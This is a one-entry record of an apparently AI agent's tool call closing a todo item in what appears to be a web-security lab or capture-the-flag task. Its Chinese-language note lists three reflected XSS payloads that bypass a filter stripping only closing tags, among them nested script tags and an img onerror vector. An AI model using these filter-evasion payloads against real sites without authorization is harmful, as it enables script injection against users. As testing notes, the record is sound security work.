# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"close":[{"id":"d2","outcome":"resolved","reason":"已构造并验证多条含 'XSS' 的 payload：`\u003c\u003cscript\u003escript\u003ealert('XSS')\u003c\u003c/script\u003e/script\u003e` 回显 `script\u003ealert('XSS')/script\u003e`，`\u003cscrscriptipt\u003ealert('XSS')\u003c/scrscriptipt\u003e` 回显 `alert('XSS')`，`\u003cimg/src=x/onerror=alert('XSS')//` 原样回显；服务端仅剥离闭合标签且无 HTML 实体编码，反射型 XSS 注入点成立并已沉淀 xss_injection_point。","refs":["xss_injection_point"]}]}}
```

